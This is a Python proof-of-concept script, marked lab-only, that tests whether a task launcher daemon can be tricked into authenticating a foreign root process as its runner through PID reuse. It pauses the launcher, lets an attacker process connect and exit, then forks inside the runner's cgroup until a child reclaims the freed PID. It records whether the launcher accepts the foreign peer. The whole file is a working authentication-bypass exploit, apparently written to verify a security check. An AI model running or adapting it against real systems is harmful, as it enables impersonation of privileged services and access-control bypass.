#!/usr/bin/env python3
# LAB ONLY (V6): try to make the launcher authenticate a foreign root peer as the runner by PID reuse, on a kernel
# without SO_PEERPIDFD. Needs root, a small kernel.pid_max, and the runner unit's cgroup directory to move a process into.
#   pidreuse.py <launcher-pid> <runner cgroup.procs files, comma separated> <rounds>
# Per round: stop the launcher (SIGSTOP); a foreign root process (its own transient cgroup) connects to the launcher
# socket, sends {"v":1,"op":"list"} and exits (its PID is now free, but SO_PEERCRED still carries it); a spawner that
# sits in the runner's cgroup forks until a child gets exactly that PID (that child stays alive); SIGCONT the launcher,
# which reads the cgroup of the PID (now the runner's) and, on its second read, the same. Reply "peer_refused" = the check
# held; anything else (a list reply) = a foreign process was authenticated as the runner. Prints one JSON line.
import json, os, signal, socket, sys, time

SOCK = "/run/cronhub-task-launcher.sock"
launcher, procs, rounds = int(sys.argv[1]), sys.argv[2], int(sys.argv[3])

import array

def send_fd(sock, fd):
    sock.sendmsg([b"x"], [(socket.SOL_SOCKET, socket.SCM_RIGHTS, array.array("i", [fd]))])

def recv_fd(sock):
    msg, anc, _, _ = sock.recvmsg(1, socket.CMSG_LEN(4))
    for level, typ, data in anc:
        if level == socket.SOL_SOCKET and typ == socket.SCM_RIGHTS:
            return array.array("i", data[:4])[0]
    raise RuntimeError("no fd received")

def one_round():
    # the connection must outlive the attacker process: connect in the parent after forking a child that does nothing but
    # own the PID would not give the recorded PID. So the attacker child connects, passes the socket to us and exits.
    parent_end, child_end = socket.socketpair()
    pid = os.fork()
    if pid == 0:
        parent_end.close()
        s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        s.connect(SOCK)
        s.sendall(b'{"v":1,"op":"list"}\n')
        s.shutdown(socket.SHUT_WR)  # EOF for the launcher's read although the parent keeps a copy of the descriptor
        send_fd(child_end, s.fileno())
        os._exit(0)
    child_end.close()
    fd = recv_fd(parent_end)
    os.waitpid(pid, 0)  # attacker gone, pid free
    return pid, socket.socket(fileno=fd)

results = {"rounds": 0, "reused": 0, "accepted_foreign": 0, "refused": 0, "other": 0, "pid_max": int(open("/proc/sys/kernel/pid_max").read())}
t_end = time.time() + float(os.environ.get("PIDREUSE_SECONDS", "240"))
while results["rounds"] < rounds and time.time() < t_end:
    results["rounds"] += 1
    os.kill(launcher, signal.SIGSTOP)
    try:
        victim, conn = one_round()
        # spawner: this process is moved into the runner's cgroup, forks until a child has the victim pid
        keep = None
        sp = os.fork()
        if sp == 0:
            for p in procs.split(","):  # hybrid: both the name=systemd hierarchy and the unified one (the product reads 0::)
                with open(p, "w") as f:
                    f.write(str(os.getpid()))
            got = False
            for _ in range(results["pid_max"] * 3):
                c = os.fork()
                if c == 0:
                    if os.getpid() == victim:
                        time.sleep(15)
                    os._exit(0)
                if c == victim:
                    got = True
                    break
                os.waitpid(c, 0)
            os._exit(0 if got else 1)
        _, st = os.waitpid(sp, 0)
        reused = os.WEXITSTATUS(st) == 0
        if reused:
            results["reused"] += 1
    finally:
        os.kill(launcher, signal.SIGCONT)
    if reused:
        conn.settimeout(10)
        try:
            reply = conn.recv(65536).decode(errors="replace")
        except OSError as e:
            reply = "error:" + str(e)
        if "peer_refused" in reply or reply == "":
            results["refused"] += 1
        elif '"ok":true' in reply.replace(" ", "") or "tasks" in reply or '"v"' in reply:
            results["accepted_foreign"] += 1; results["sample_reply"] = reply[:200]
        else:
            results["other"] += 1; results.setdefault("other_replies", []).append(reply[:120])
    conn.close()
    time.sleep(0.2)
print(json.dumps(results))
